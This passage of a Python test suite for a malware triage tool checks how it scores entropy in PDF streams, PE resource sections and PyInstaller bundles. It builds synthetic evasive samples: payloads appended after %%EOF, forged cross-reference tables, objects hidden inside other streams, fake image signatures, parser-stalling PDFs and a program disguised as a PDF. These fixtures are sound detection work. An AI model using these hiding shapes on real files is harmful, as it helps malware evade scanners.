def _window_outside(gap_bytes):
    """One 8 KiB window: random region bytes, then a 2 KiB gap of the given
    bytes outside every region, then random region bytes again."""
    rng = random.Random(25)
    window = rng.randbytes(3000) + gap_bytes + rng.randbytes(8192 - 3000 - len(gap_bytes))
    data = b"\x00" * 16384 + window + b"\x00" * 40960
    extractor = EntropyExtractor()
    ctx = {"size": len(data), "format_regions": [(0, 16384 + 3000),
                                                 (16384 + 3000 + len(gap_bytes), 60000)]}
    extractor.begin(Path("x"), ctx, DEFAULT_CONFIG)
    extractor.feed(data)
    return extractor.finish(Path("x"), ctx, DEFAULT_CONFIG)


def test_quiet_text_between_regions_does_not_make_a_window_outside():
    """On 14 ordinary PDFs, every window v0.7.19 counted as outside held
    dictionaries between small streams: quiet text, 0.3 to 0.7 of random."""
    text = (b"<< /Type /XObject /Subtype /Image /Width 10 /Height 50 /BitsPerComponent 8 >>\n"
            * 30)[:2048]
    result = _window_outside(text)
    assert result["high_entropy_windows"] == 1 and result["hot_outside_format_regions"] == 0


def test_random_bytes_between_regions_still_make_it_outside():
    result = _window_outside(random.Random(26).randbytes(2048))
    assert result["high_entropy_windows"] == 1 and result["hot_outside_format_regions"] == 1


def test_a_pdf_of_many_small_streams_is_the_pdfs(write):
    """The shape the drill found: several compressed pictures to a window,
    with their dictionaries between them adding up past a sixteenth."""
    rng = random.Random(27)
    entries = b"/Type /XObject /Subtype /Image /Width 10 /Height 50 /BitsPerComponent 8 " \
              b"/ColorSpace /DeviceRGB /Decode [0 1 0 1 0 1] /Interpolate false " * 3 + \
              b"/Filter /FlateDecode"
    streams = [_PDF_TEXT] + [(entries, _deflated(rng.randbytes(1500))) for _ in range(24)] \
        + [_PDF_TEXT]
    report = analyse(write("a.pdf", build_pdf(streams)))
    finding = _pdf_hotspot(report)
    assert finding is not None and finding["severity"] == "low"
    assert "high_file_entropy" not in {f["key"] for f in report.findings}


# v0.7.21: a stream is the PDF's when its cross-reference lists it, it is a
# whole object, and its bytes decode as the filter it declares.

from maltriage.fixtures import build_jpeg


def _pdf_document(bodies, listed=None, numbers=None, trailer=b"", appended=b"", free=()):
    """A PDF of the given object bodies, with a classic cross-reference
    table listing the ones in `listed` (all by default) under the numbers in
    `numbers` (1, 2, ... by default), so a test can leave an object out of
    the table or give the table a number the object does not carry."""
    out = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for number, body in enumerate(bodies, start=1):
        offsets.append(len(out))
        out += b"%d 0 obj\n" % number + body + b"\nendobj\n"
    table = len(out)
    out += b"xref\n0 1\n0000000000 65535 f \n"
    for index, offset in enumerate(offsets):
        if listed is None or index in listed:
            number = numbers[index] if numbers else index + 1
            out += b"%d 1\n%010d 00000 %s \n" % (number, offset, b"f" if index in free else b"n")
    out += (b"trailer\n<< /Size %d /Root 1 0 R " % (len(bodies) + 1) + trailer +
            b">>\nstartxref\n%d\n%%%%EOF\n" % table)
    return bytes(out) + appended


def _stream(data, entries=b"/Filter /FlateDecode"):
    return b"<< " + entries + b" /Length %d >>\nstream\n" % len(data) + data + b"\nendstream"


_CATALOG = b"<< /Type /Catalog >>"
_QUIET = _stream(_PDF_TEXT[1], b"")


def _hot_pdf(write, data, name="a.pdf"):
    report = analyse(write(name, data))
    return _pdf_hotspot(report)["severity"], report


def test_a_listed_stream_that_inflates_is_the_pdfs(write):
    severity, report = _hot_pdf(write, _pdf_document(
        [_CATALOG, _QUIET, _stream(_deflated(random.Random(30).randbytes(24000))), _QUIET]))
    assert severity == "low"
    assert report.data["filetype"]["pdf_streams"] == {
        "streams": 3, "regions": 1, "cross_reference": True, "encrypted": False,
        "not_compressing": 1}


def test_stream_syntax_appended_after_the_end_is_not_a_region(write):
    """The shape the review found: an object's worth of text either side of
    a payload, after `%%EOF`, with or without one of its own."""
    fake = b"9 0 obj\n" + _stream(_deflated(random.Random(31).randbytes(24000))) + b"\nendobj\n"
    for tail in (b"", b"%%EOF\n"):
        data = _pdf_document([_CATALOG, _QUIET, _QUIET], appended=b"\x00" * 9000 + fake + tail)
        severity, report = _hot_pdf(write, data)
        assert severity == "medium"
        assert report.data["filetype"]["pdf_streams"]["regions"] == 0
        assert [s.listed for s in pdf_module.streams(data)] == [True, True]


def test_an_incremental_update_is_the_pdfs_own(write):
    """The same object, appended with a cross-reference section of its own
    that names the one before: an ordinary saved edit, and a region."""
    base = _pdf_document([_CATALOG, _QUIET, _QUIET])
    previous = int(re.findall(rb"startxref\n(\d+)", base)[-1])
    at = len(base)
    update = b"9 0 obj\n" + _stream(_deflated(random.Random(32).randbytes(24000))) + b"\nendobj\n"
    table = at + len(update)
    update += (b"xref\n9 1\n%010d 00000 n \ntrailer\n<< /Size 10 /Root 1 0 R /Prev %d >>\n"
               b"startxref\n%d\n%%%%EOF\n" % (at, previous, table))
    severity, report = _hot_pdf(write, base + update)
    assert severity == "low"
    assert report.data["filetype"]["pdf_streams"]["streams"] == 3


def test_a_stream_the_cross_reference_does_not_list_is_not_a_region(write):
    hot = _stream(_deflated(random.Random(33).randbytes(24000)))
    severity, _ = _hot_pdf(write, _pdf_document([_CATALOG, _QUIET, hot, _QUIET], listed={0, 1, 3}))
    assert severity == "medium"


def test_an_object_that_is_not_the_number_listed_is_not_a_region(write):
    hot = _stream(_deflated(random.Random(34).randbytes(24000)))
    severity, _ = _hot_pdf(write, _pdf_document([_CATALOG, _QUIET, hot, _QUIET],
                                            numbers=[1, 2, 7, 4]))
    assert severity == "medium"


def test_stream_syntax_inside_another_streams_data_is_not_an_object(write):
    """A quiet stream carrying a whole object's text around a deflated
    payload; even with the table pointing into it, the inner object is the
    outer stream's bytes."""
    inner = b"\n9 0 obj\n" + _stream(_deflated(random.Random(35).randbytes(24000))) + b"\nendobj\n"
    outer = b"q Q\n" * 2000 + inner + b"q Q\n" * 2000
    data = _pdf_document([_CATALOG, _stream(outer, b""), _QUIET])
    severity, _ = _hot_pdf(write, data)
    assert severity == "medium"
    # Now make the table list the inner object too.
    inner_at = data.index(b"9 0 obj")
    table = int(re.findall(rb"startxref\n(\d+)", data)[-1])
    forged = data[:table] + data[table:].replace(
        b"trailer", b"9 1\n%010d 00000 n \ntrailer" % inner_at, 1)
    assert pdf_module.cross_reference(forged) >= {(9, inner_at)}
    assert all(s.number != 9 for s in pdf_module.streams(forged))
    severity, _ = _hot_pdf(write, forged, "b.pdf")
    assert severity == "medium"


def test_a_stream_with_no_filter_is_not_a_region(write):
    severity, _ = _hot_pdf(write, _pdf_document(
        [_CATALOG, _QUIET, _stream(random.Random(36).randbytes(24000), b""), _QUIET]))
    assert severity == "medium"


def test_a_filter_with_nothing_to_check_is_not_a_region(write):
    for name in (b"JBIG2Decode", b"CCITTFaxDecode", b"LZWDecode", b"Crypt"):
        severity, _ = _hot_pdf(write, _pdf_document(
            [_CATALOG, _QUIET, _stream(random.Random(37).randbytes(24000),
                                       b"/Filter /" + name), _QUIET]))
        assert severity == "medium", name


def test_only_the_bytes_that_inflate_are_a_region(write):
    """Deflate data with random bytes after its end, inside one stream."""
    data = _deflated(b"q Q\n" * 3000) + random.Random(38).randbytes(24000)
    found = pdf_module.streams(_pdf_document([_CATALOG, _QUIET, _stream(data), _QUIET]))
    stream = found[1]
    assert stream.decoded_to - stream.start == len(_deflated(b"q Q\n" * 3000))
    severity, _ = _hot_pdf(write, _pdf_document([_CATALOG, _QUIET, _stream(data), _QUIET]))
    assert severity == "medium"


def test_a_jpeg_stream_is_a_region_to_its_end_of_image(write):
    picture = build_jpeg(random.Random(39).randbytes(24000))
    severity, _ = _hot_pdf(write, _pdf_document(
        [_CATALOG, _QUIET, _stream(picture, b"/Filter /DCTDecode"), _QUIET]))
    assert severity == "low"
    appended = picture + random.Random(40).randbytes(24000)
    severity, _ = _hot_pdf(write, _pdf_document(
        [_CATALOG, _QUIET, _stream(appended, b"/Filter /DCTDecode"), _QUIET]), "b.pdf")
    assert severity == "medium"


def _codestream(tile):
    siz = b"\x00\x00" + struct.pack(">IIIIIIII", 64, 64, 0, 0, 64, 64, 0, 0) + \
        b"\x00\x01\x07\x01\x01"
    main = b"\xff\x4f" + b"\xff\x51" + struct.pack(">H", len(siz) + 2) + siz
    part = b"\xff\x93" + tile
    sot = b"\xff\x90" + struct.pack(">HHIBB", 10, 0, 12 + len(part), 0, 1)
    return main + sot + part + b"\xff\xd9"


def test_a_jpeg_2000_stream_is_walked_through_its_tile_parts(write):
    tile = random.Random(41).randbytes(24000)
    for picture in (_codestream(tile),
                    b"\x00\x00\x00\x0cjP  \r\n\x87\n" +
                    struct.pack(">I", 8 + len(_codestream(tile))) + b"jp2c" + _codestream(tile)):
        severity, _ = _hot_pdf(write, _pdf_document(
            [_CATALOG, _QUIET, _stream(picture, b"/Filter /JPXDecode"), _QUIET]))
        assert severity == "low"
    severity, _ = _hot_pdf(write, _pdf_document(
        [_CATALOG, _QUIET, _stream(b"\xff\x4f\xff\x51" + tile + b"\xff\xd9",
                                   b"/Filter /JPXDecode"), _QUIET]), "b.pdf")
    assert severity == "medium"


def test_an_encrypted_pdfs_streams_are_not_regions(write):
    severity, report = _hot_pdf(write, _pdf_document(
        [_CATALOG, _QUIET, _stream(_deflated(random.Random(42).randbytes(24000))), _QUIET],
        trailer=b"/Encrypt 9 0 R "))
    assert severity == "medium" and report.data["filetype"]["pdf_streams"]["encrypted"]


def test_a_pdf_whose_cross_reference_does_not_read_has_no_regions(write):
    """Scored as before v0.7.19; its attachment is still counted."""
    data = _pdf_document([_CATALOG, _QUIET,
                      _stream(_deflated(random.Random(43).randbytes(24000)),
                              b"/Type /EmbeddedFile /Filter /FlateDecode"),
                      _stream(_deflated(random.Random(44).randbytes(24000))), _QUIET])
    broken = re.sub(rb"startxref\n\d+", b"startxref\n12", data)
    severity, report = _hot_pdf(write, broken)
    assert severity == "medium"
    assert report.data["filetype"]["pdf_embedded_files"] == 1
    assert report.data["filetype"]["pdf_streams"]["cross_reference"] is False
    assert report.data["filetype"]["pdf_streams"]["regions"] == 0


def test_names_are_read_with_their_escapes(write):
    data = _pdf_document([_CATALOG, _QUIET,
                      _stream(_deflated(random.Random(45).randbytes(24000)),
                              b"/Type /Embedded#46ile /Fi#6cter /Fl#61teDecode"), _QUIET])
    found = pdf_module.streams(data)
    assert found[1].embedded
    _, report = _hot_pdf(write, data)
    assert report.data["filetype"]["pdf_embedded_files"] == 1


def test_an_attachment_named_inside_an_object_stream_is_found():
    """A modern writer puts the file specification in a compressed object
    stream, where a search of the file's text cannot see it."""
    specification = b"6 0 << /Type /Filespec /F (a.exe) /EF << /F 3 0 R >> >>"
    data = _pdf_document([_CATALOG, _QUIET,
                      _stream(_deflated(random.Random(46).randbytes(24000))),
                      _stream(_deflated(specification),
                              b"/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode")])
    assert [s.embedded for s in pdf_module.streams(data)] == [False, True, False]


def test_a_dictionary_is_read_with_its_strings_and_nesting():
    """`>> stream` inside a string, and a `/Length` inside a nested
    dictionary, are not the stream's."""
    body = _deflated(random.Random(47).randbytes(3000))
    entries = (b"/Title (a >> stream \\) still a string) /DecodeParms << /Length 5 >> "
               b"/Filter /FlateDecode % a comment >> stream\n")
    data = _pdf_document([_CATALOG, b"<< " + entries + b" /Length %d >>\nstream\n" % len(body)
                      + body + b"\nendstream"])
    (stream,) = pdf_module.streams(data)
    assert data[stream.start:stream.end] == body and stream.decoded_to == stream.end


def test_an_indirect_length_is_followed_and_a_wrong_one_falls_back():
    body = _deflated(random.Random(48).randbytes(3000))
    indirect = b"<< /Filter /FlateDecode /Length 3 0 R >>\nstream\n" + body + b"\nendstream"
    data = _pdf_document([_CATALOG, indirect, b"%d" % len(body)])
    assert [data[s.start:s.end] for s in pdf_module.streams(data)] == [body]
    wrong = b"<< /Filter /FlateDecode /Length 99999 >>\nstream\n" + body + b"\nendstream"
    data = _pdf_document([_CATALOG, wrong])
    assert [data[s.start:s.end] for s in pdf_module.streams(data)] == [body]


def test_the_cross_reference_agrees_with_qpdf(tmp_path):
    """pikepdf writes a table, then cross-reference streams with predictors
    and object streams; every stream qpdf reads is listed, and every
    deflated stream is a region exactly as long as its raw bytes."""
    pikepdf = pytest.importorskip("pikepdf")
    rng = random.Random(49)
    document = pikepdf.new()
    for _ in range(3):
        document.add_blank_page()
    for page in document.pages:
        page.Contents = pikepdf.Stream(document, b"q 1 0 0 1 0 0 cm Q\n" * 400)
        picture = pikepdf.Stream(document, rng.randbytes(6000))
        picture.Type, picture.Subtype = pikepdf.Name.XObject, pikepdf.Name.Image
        page.Resources = pikepdf.Dictionary(XObject=pikepdf.Dictionary(Im0=picture))
    for mode in (pikepdf.ObjectStreamMode.disable, pikepdf.ObjectStreamMode.generate):
        path = tmp_path / f"{mode}.pdf"
        document.save(path, object_stream_mode=mode, compress_streams=True)
        data = path.read_bytes()
        listed = {number for number, _ in pdf_module.cross_reference(data)}
        reread = pikepdf.open(path)  # binary API
        raws = []
        for obj in reread.objects:
            if isinstance(obj, pikepdf.Stream) and obj.get("/Type") != "/XRef":
                assert obj.objgen[0] in listed
                if obj.get("/Filter") == "/FlateDecode":
                    raws.append(len(obj.read_raw_bytes()))
        walk = pdf_module.regions(path, len(data), 1 << 30)
        assert walk.cross_reference
        # The rest is the cross-reference stream, which qpdf does not list.
        own = sum(1 for s in pdf_module.streams(data)
                  if re.search(rb"/Type\s*/XRef", s.dictionary))
        lengths = collections.Counter(n for _, n in walk.regions)
        assert collections.Counter(raws) <= lengths
        assert len(walk.regions) == len(raws) + own


@pytest.mark.parametrize("shape", ["unclosed dictionaries", "no endstream", "open /EF",
                                   "a /Prev loop", "a cross-reference stream of nothing",
                                   "a table that claims a million entries"])
def test_a_hostile_pdf_is_read_in_bounded_time(shape):
    """Every cost here is driven by what the file says, so each is bounded
    per file rather than per object."""
    head = b"%PDF-1.7\n"
    if shape == "unclosed dictionaries":
        data = head + b"".join(b"%d 0 obj\n<< /A " % n + b"x" * 40 + b"\n" for n in range(60000))
    elif shape == "no endstream":
        data = head + b"".join(b"%d 0 obj\n<< >>\nstream\n" % n + b"x" * 30 + b"\n"
                               for n in range(60000))
    elif shape == "open /EF":
        data = head + b"/EF << 1 0 R " * 200000
    elif shape == "a /Prev loop":
        data = head + b"xref\n0 1\n0000000000 65535 f \ntrailer\n<< /Prev 9 /Size 1 >>\n" \
                      b"startxref\n9\n%%EOF\n"
    elif shape == "a cross-reference stream of nothing":
        body = b"<< /Type /XRef /W [1 4 2] /Size 99999999 /Index [0 99999999] /Length 0 >>"
        data = head + b"1 0 obj\n" + body + b"\nstream\n\nendstream\nendobj\n" \
            b"startxref\n9\n%%EOF\n"
    else:
        data = head + b"xref\n0 1000000\n0000000000 65535 f \ntrailer\n<< >>\nstartxref\n9\n%%EOF\n"
    started = time.monotonic()
    for s in pdf_module.streams(data) or []:
        assert 0 <= s.start <= s.end <= len(data)
    assert time.monotonic() - started < 10


def test_an_object_listed_past_the_last_eof_is_not_a_region(write):
    """A table may point anywhere; what follows the last `%%EOF` is
    appended, whatever points at it."""
    base = _pdf_document([_CATALOG, _QUIET, _QUIET])
    table = int(re.findall(rb"startxref\n(\d+)", base)[-1])
    at = len(base) + 9000
    forged = base[:table] + base[table:].replace(b"trailer", b"9 1\n%010d 00000 n \ntrailer" % at, 1)
    forged = forged + b"\x00" * (at - len(forged)) + b"9 0 obj\n" + \
        _stream(_deflated(random.Random(50).randbytes(24000))) + b"\nendobj\n" + b"\x00" * 9000
    assert any(s.number == 9 for s in pdf_module.streams(forged))
    severity, report = _hot_pdf(write, forged)
    assert severity == "medium" and report.data["filetype"]["pdf_streams"]["regions"] == 0


def test_a_stream_object_that_never_ends_is_not_one():
    body = _deflated(random.Random(51).randbytes(3000))
    whole = _pdf_document([_CATALOG, _stream(body)])
    assert len(pdf_module.streams(whole)) == 1
    at = whole.index(b"endstream")
    for cut in (b"endobj", b"endstream"):
        where = whole.index(cut, at)
        broken = whole[:where] + b" " * len(cut) + whole[where + len(cut):]
        assert pdf_module.streams(broken) == []


def test_a_free_entry_is_not_an_object():
    hot = _stream(_deflated(random.Random(52).randbytes(3000)))
    data = _pdf_document([_CATALOG, hot, hot], free={2})
    assert [s.number for s in pdf_module.streams(data)] == [2]


def _xref_stream_pdf(bodies, kinds):
    """Objects listed by an unfiltered cross-reference stream, `/W [1 4 2]`,
    each entry of the kind given: 1 in use, 0 free, 2 in an object stream."""
    out = bytearray(b"%PDF-1.7\n")
    offsets = []
    for number, body in enumerate(bodies, start=1):
        offsets.append(len(out))
        out += b"%d 0 obj\n" % number + body + b"\nendobj\n"
    rows = b"\x00" + struct.pack(">IH", 0, 65535)
    for offset, kind in zip(offsets, kinds):
        rows += bytes([kind]) + struct.pack(">IH", offset, 0)
    number = len(bodies) + 1
    at = len(out)
    rows += b"\x01" + struct.pack(">IH", at, 0)
    out += (b"%d 0 obj\n<< /Type /XRef /W [1 4 2] /Size %d /Root 1 0 R /Length %d >>\n"
            b"stream\n" % (number, number + 1, len(rows)) + rows +
            b"\nendstream\nendobj\nstartxref\n%d\n%%%%EOF\n" % at)
    return bytes(out)


def test_a_cross_reference_stream_lists_only_objects_in_use():
    hot = _stream(_deflated(random.Random(53).randbytes(3000)))
    for kinds, expected in (([1, 1, 1], [2, 3]), ([1, 1, 0], [2]), ([1, 2, 1], [3])):
        data = _xref_stream_pdf([_CATALOG, hot, hot], kinds)
        numbers = [s.number for s in pdf_module.streams(data)
                   if not re.search(rb"/Type\s*/XRef", s.dictionary)]
        assert numbers == expected, kinds


def test_a_value_is_never_read_past_a_string_or_a_nested_dictionary():
    body = _deflated(random.Random(54).randbytes(3000))
    for entries in (b"/Type (x) /EmbeddedFile /Filter /FlateDecode",
                    b"/Filter << /A 1 >> /FlateDecode"):
        data = _pdf_document([_CATALOG, _stream(body, entries)])
        (stream,) = pdf_module.streams(data)
        assert not stream.embedded
        assert ("Type" in entries.decode()) == (stream.decoded_to is not None)


def test_a_jpeg_2000_stream_is_a_region_only_to_its_own_end(write):
    """Random bytes inside the codestream's box after its end of
    codestream, and random bytes after an end of codestream that happen to
    end with one: neither is the picture's."""
    tile = random.Random(55).randbytes(24000)
    tail = random.Random(56).randbytes(24000)
    inside_box = _codestream(tile) + tail
    boxed = (b"\x00\x00\x00\x0cjP  \r\n\x87\n" + struct.pack(">I", 8 + len(inside_box)) +
             b"jp2c" + inside_box)
    for picture in (boxed, _codestream(tile) + tail + b"\xff\xd9"):
        severity, _ = _hot_pdf(write, _pdf_document(
            [_CATALOG, _QUIET, _stream(picture, b"/Filter /JPXDecode"), _QUIET]))
        assert severity == "medium"


def test_only_a_stream_of_a_kilobyte_or_more_is_counted_as_not_compressing():
    """Deflate's few bytes of overhead make every short stream decode to no
    more than it holds; on 501 ordinary PDFs no stream of 1 KiB or more did."""
    small = _stream(_deflated(random.Random(57).randbytes(200)))
    large = _stream(_deflated(random.Random(58).randbytes(2000)))
    found = pdf_module.streams(_pdf_document([_CATALOG, small, large]))
    assert [s.not_compressing for s in found] == [False, True]


# v0.7.22: a resource section hot only because of the pictures it declares.

from maltriage import pe as pe_module
from maltriage.fixtures import SECTION_CODE as _CODE, SECTION_DATA as _DATA


def _picture(seed, size=12000):
    return build_png(random.Random(seed).randbytes(size))


def _seh(write, data, name="a.exe"):
    report = analyse(write(name, data))
    found = [f for f in report.findings if f["key"] == "section_entropy_high"]
    return (found[0] if found else None), report


def _rsrc(report):
    return next(s for s in report.data["pe"]["sections"] if s["name"] == ".rsrc")


@needs_pefile
def test_a_resource_section_hot_only_from_its_pictures_is_low(write):
    finding, report = _seh(write, build_pe(resources=[(3, _picture(60)), (14, _picture(61)),
                                                      (10, _picture(62))]))
    assert finding["severity"] == "low"
    assert "image(s) it declares" in finding["detail"]
    section = _rsrc(report)
    assert section["image_resources"] == 3 and section["entropy_ratio_without_declared"] < 0.94


@needs_pefile
def test_a_payload_beside_the_pictures_keeps_it_medium(write):
    finding, report = _seh(write, build_pe(resources=[
        (3, _picture(63)), (10, random.Random(64).randbytes(30000))]))
    assert finding["severity"] == "medium"
    assert _rsrc(report)["entropy_ratio_without_declared"] >= 0.94


@needs_pefile
def test_a_resource_section_with_no_directory_keeps_it_medium(write):
    """The packed-controls stub: random bytes in a section called .rsrc."""
    finding, report = _seh(write, build_pe(sections=[
        (".text", _CODE, b"\x90" * 0x400),
        (".rsrc", _DATA, random.Random(65).randbytes(40000))]))
    assert finding["severity"] == "medium"
    assert "entropy_ratio_without_declared" not in _rsrc(report)


@needs_pefile
def test_only_a_picture_whose_structure_holds_is_one(write):
    """Bytes after a picture's end, and random bytes behind a PNG
    signature, are not the picture's."""
    appended = _picture(66, 4000) + random.Random(67).randbytes(30000)
    pretend = b"\x89PNG\r\n\x1a\n" + random.Random(68).randbytes(30000)
    for name, blob in (("a.exe", appended), ("b.exe", pretend)):
        finding, _ = _seh(write, build_pe(resources=[(3, _picture(69)), (10, blob)]), name)
        assert finding["severity"] == "medium", name


@needs_pefile
def test_another_hot_section_keeps_it_medium(write):
    finding, _ = _seh(write, build_pe(
        sections=[(".text", _CODE, b"\x90" * 0x400),
                  (".data", _DATA, random.Random(70).randbytes(30000))],
        resources=[(3, _picture(71)), (14, _picture(72))]))
    assert finding["severity"] == "medium"
    assert ".data" in finding["detail"] and "without the" not in finding["detail"]


@needs_pefile
def test_a_picture_two_resources_share_is_taken_out_once(write):
    """Two data entries pointing at one picture: subtracting it twice would
    leave a histogram of negative counts."""
    data = bytearray(build_pe(resources=[(3, _picture(73)), (3, _picture(74)),
                                         (10, random.Random(75).randbytes(9000))]))
    parsed = pefile.PE(data=bytes(data))
    leaves = [leaf.data.struct for kind in parsed.DIRECTORY_ENTRY_RESOURCE.entries
              for name in kind.directory.entries for leaf in name.directory.entries]
    first, second = leaves[0], leaves[1]
    at = second.get_file_offset()
    struct.pack_into("<II", data, at, first.OffsetToData, first.Size)
    section = next(s for s in parsed.sections if s.Name.startswith(b".rsrc"))
    spans = pe_module.resource_images(
        bytes(data), parsed.OPTIONAL_HEADER.DATA_DIRECTORY[2].VirtualAddress,
        {"virtual_address": section.VirtualAddress, "raw_pointer": section.PointerToRawData},
        section.SizeOfRawData)
    assert len(spans) == 1
    _, report = _seh(write, bytes(data))
    assert 0 <= _rsrc(report)["entropy_ratio_without_declared"] <= 1.0


@needs_pefile
@pytest.mark.parametrize("shape", ["a loop", "many entries", "leaves past the section"])
def test_a_hostile_resource_tree_is_read_in_bounded_time(shape):
    data = bytearray(build_pe(resources=[(3, _picture(76, 3000))]))
    parsed = pefile.PE(data=bytes(data))
    section = next(s for s in parsed.sections if s.Name.startswith(b".rsrc"))
    root = section.PointerToRawData
    if shape == "a loop":
        # The type entry points back at the root directory.
        struct.pack_into("<I", data, root + 16 + 4, 0x80000000)
    elif shape == "many entries":
        struct.pack_into("<HH", data, root + 12, 0, 0xFFFF)
    else:
        leaf = root + struct.unpack_from("<I", data, root + 16 + 4)[0] & 0x7FFFFFFF
        struct.pack_into("<I", data, leaf + 16 + 4, 0x7FFFFFF0)
    started = time.monotonic()
    spans = pe_module.resource_images(
        bytes(data), section.VirtualAddress,
        {"virtual_address": section.VirtualAddress, "raw_pointer": section.PointerToRawData},
        section.SizeOfRawData)
    assert time.monotonic() - started < 5
    assert all(root <= lo < hi <= root + section.SizeOfRawData for lo, hi in spans)


@needs_pefile
def test_a_resource_whose_data_is_in_another_section_is_not_a_picture_here(write):
    """A data entry pointing at a picture in `.text`: taking it out of the
    resource section's histogram would subtract bytes that were never in it."""
    picture = _picture(77, 20000)
    data = bytearray(build_pe(sections=[(".text", _CODE, b"\x90" * 0x200 + picture)],
                              resources=[(3, _picture(78)),
                                         (10, random.Random(79).randbytes(9000))]))
    parsed = pefile.PE(data=bytes(data))
    text = next(s for s in parsed.sections if s.Name.startswith(b".text"))
    leaf = [leaf.data.struct for kind in parsed.DIRECTORY_ENTRY_RESOURCE.entries
            for name in kind.directory.entries for leaf in name.directory.entries][-1]
    section = next(s for s in parsed.sections if s.Name.startswith(b".rsrc"))
    # An address before the section, chosen so that a reader that did not
    # check would land its file offset exactly on the picture in `.text`.
    picture_at = text.PointerToRawData + 0x200
    rva = section.VirtualAddress - (section.PointerToRawData - picture_at)
    struct.pack_into("<II", data, leaf.get_file_offset(), rva, len(picture))
    spans = pe_module.resource_images(
        bytes(data), section.VirtualAddress,
        {"virtual_address": section.VirtualAddress, "raw_pointer": section.PointerToRawData},
        section.SizeOfRawData)
    assert len(spans) == 1
    assert all(section.PointerToRawData <= lo for lo, _ in spans)


@needs_pefile
def test_a_section_scored_only_in_part_is_judged_on_the_part_scored(write):
    """v0.7.26: a section larger than `pe_region_entropy_bytes` is scored on
    its first that many bytes, and the declared resources are taken out of
    those; a payload among them still holds it."""
    pictures = [(3, _picture(80 + n, 1200)) for n in range(12)]
    small = {**DEFAULT_CONFIG, "pe_region_entropy_bytes": 8192}
    report = analyse(write("a.exe", build_pe(resources=pictures)), config=small)
    finding = next(f for f in report.findings if f["key"] == "section_entropy_high")
    assert finding["severity"] == "low"
    assert "over the first 8,192 bytes it was scored on" in finding["detail"]
    payload = [(10, random.Random(79).randbytes(6000))] + pictures
    report = analyse(write("b.exe", build_pe(resources=payload)), config=small)
    finding = next(f for f in report.findings if f["key"] == "section_entropy_high")
    assert finding["severity"] == "medium"


@needs_pefile
def test_an_archive_running_past_the_part_scored_is_taken_out_of_it(write):
    """The shape the Downloads drill found: a resource section that is one
    large ZIP, scored on its first part only."""
    rng = random.Random(81)
    packed = _resource_zip([("payload.bin", rng.randbytes(60000))])
    report = analyse(write("setup.exe", build_pe(resources=[(10, packed)])),
                     config={**DEFAULT_CONFIG, "pe_region_entropy_bytes": 16384})
    section = _rsrc(report)
    assert section["entropy_sampled"] and section["archive_resources"] == 1
    assert section["declared_resource_bytes"] <= section["scored_bytes"]
    assert 0 <= section["entropy_ratio_without_declared"] <= 1
    finding = next(f for f in report.findings if f["key"] == "section_entropy_high")
    assert finding["severity"] == "low"


@needs_pefile
def test_a_picture_below_the_third_level_is_not_a_resource():
    """The loader reads three levels: type, name, language. A directory
    hung below a language entry, holding a picture no ordinary leaf points
    at, is not one of the program's resources."""
    picture = _picture(83, 3000)
    # A resource whose bytes are a directory of one entry, a data entry, and
    # a picture, laid out so their addresses can be filled in afterwards.
    nested = bytearray(16 + 8 + 16) + picture
    data = bytearray(build_pe(resources=[(3, _picture(84)), (10, bytes(nested))]))
    parsed = pefile.PE(data=bytes(data))
    section = next(s for s in parsed.sections if s.Name.startswith(b".rsrc"))
    leaves = [(kind.id, leaf) for kind in parsed.DIRECTORY_ENTRY_RESOURCE.entries
              for name in kind.directory.entries for leaf in name.directory.entries]
    holder = next(leaf for kind, leaf in leaves if kind == 10)
    blob_rva = holder.data.struct.OffsetToData
    blob_at = section.PointerToRawData + blob_rva - section.VirtualAddress
    struct.pack_into("<IIHHHH", data, blob_at, 0, 0, 0, 0, 0, 1)
    struct.pack_into("<II", data, blob_at + 16, 1, blob_rva - section.VirtualAddress + 24)
    struct.pack_into("<II", data, blob_at + 24, blob_rva + 40, len(picture))
    # Hang it below the language entry of the first resource.
    first = next(leaf for kind, leaf in leaves if kind == 3)
    entry_at = first.struct.get_file_offset()
    struct.pack_into("<I", data, entry_at + 4,
                     0x80000000 | (blob_rva - section.VirtualAddress))
    spans = pe_module.resource_images(
        bytes(data), section.VirtualAddress,
        {"virtual_address": section.VirtualAddress, "raw_pointer": section.PointerToRawData},
        section.SizeOfRawData)
    assert spans == []


# v0.7.23: what a PyInstaller program carries.

from maltriage import pyinstaller as pyinstaller_module
from maltriage.fixtures import build_pyinstaller


def _bundle(members=None, certificate=None, **kwargs):
    members = members if members is not None else [
        ("pyiboot01_bootstrap", "s", b"\xe3" + b"boot code" * 20, True),
        ("tool", "s", b"\xe3" + b"http://example.invalid/report " * 4, True),
        ("pyimod01_archive", "m", b"\xe3" + b"module" * 30, True),
        ("python312.dll", "b", build_pe(), True),
        ("pyi-contents-directory _internal", "o", b"", False),
        ("PYZ.pyz", "z", b"PYZ\x00" + random.Random(90).randbytes(3000), False),
    ]
    return build_pe(overlay=build_pyinstaller(members, **kwargs), certificate=certificate)


def _pyi(report):
    return report.data.get("archive", {}).get("pyinstaller")


@needs_pefile
def test_a_pyinstaller_program_is_opened_and_its_members_analysed(write):
    report = analyse(write("tool.exe", _bundle()))
    info = _pyi(report)
    assert info["python"] == "3.12" and info["library"] == "python312.dll"
    assert info["members"] == 6 and info["scripts"] == ["tool"]
    assert info["kinds"] == {"script": 2, "module": 1, "binary": 1, "option": 1,
                             "library archive": 1}
    assert len(report.children) == 5
    finding = next(f for f in report.findings if f["key"] == "pyinstaller_bundle")
    assert finding["severity"] == "low" and "entry script(s) tool" in finding["detail"]
    script = next(c for c in report.children if c.path.endswith("/tool"))
    assert any(f["key"] == "urls_present" for f in script.findings)


@needs_pefile
def test_a_signed_pyinstaller_program_is_found_before_its_signature(write):
    """A signature longer than the 4 KiB the cookie is looked for in: only
    reading back from where the signature starts finds it."""
    report = analyse(write("tool.exe", _bundle(certificate=b"\x30\x82" + bytes(6000))))
    assert _pyi(report)["members"] == 6


@needs_pefile
def test_a_program_inside_a_bundle_named_as_a_document_holds_it(write):
    report = analyse(write("tool.exe", _bundle([("tool", "s", b"\xe3code", True),
                                                ("invoice.pdf", "x", build_pe(), True)])))
    assert report.severity == "high"


def test_a_cookie_that_does_not_describe_its_archive_is_not_believed(tmp_path):
    whole = build_pyinstaller([("tool", "s", b"\xe3code" * 50, True)])
    path = tmp_path / "a.bin"
    for data in (b"\x00" * 20 + whole[-88:],                     # starts before the file
                 whole[:-88] + whole[-88:-80] + struct.pack("!I", len(whole) - 7)
                 + whole[-76:],                                 # length disagrees
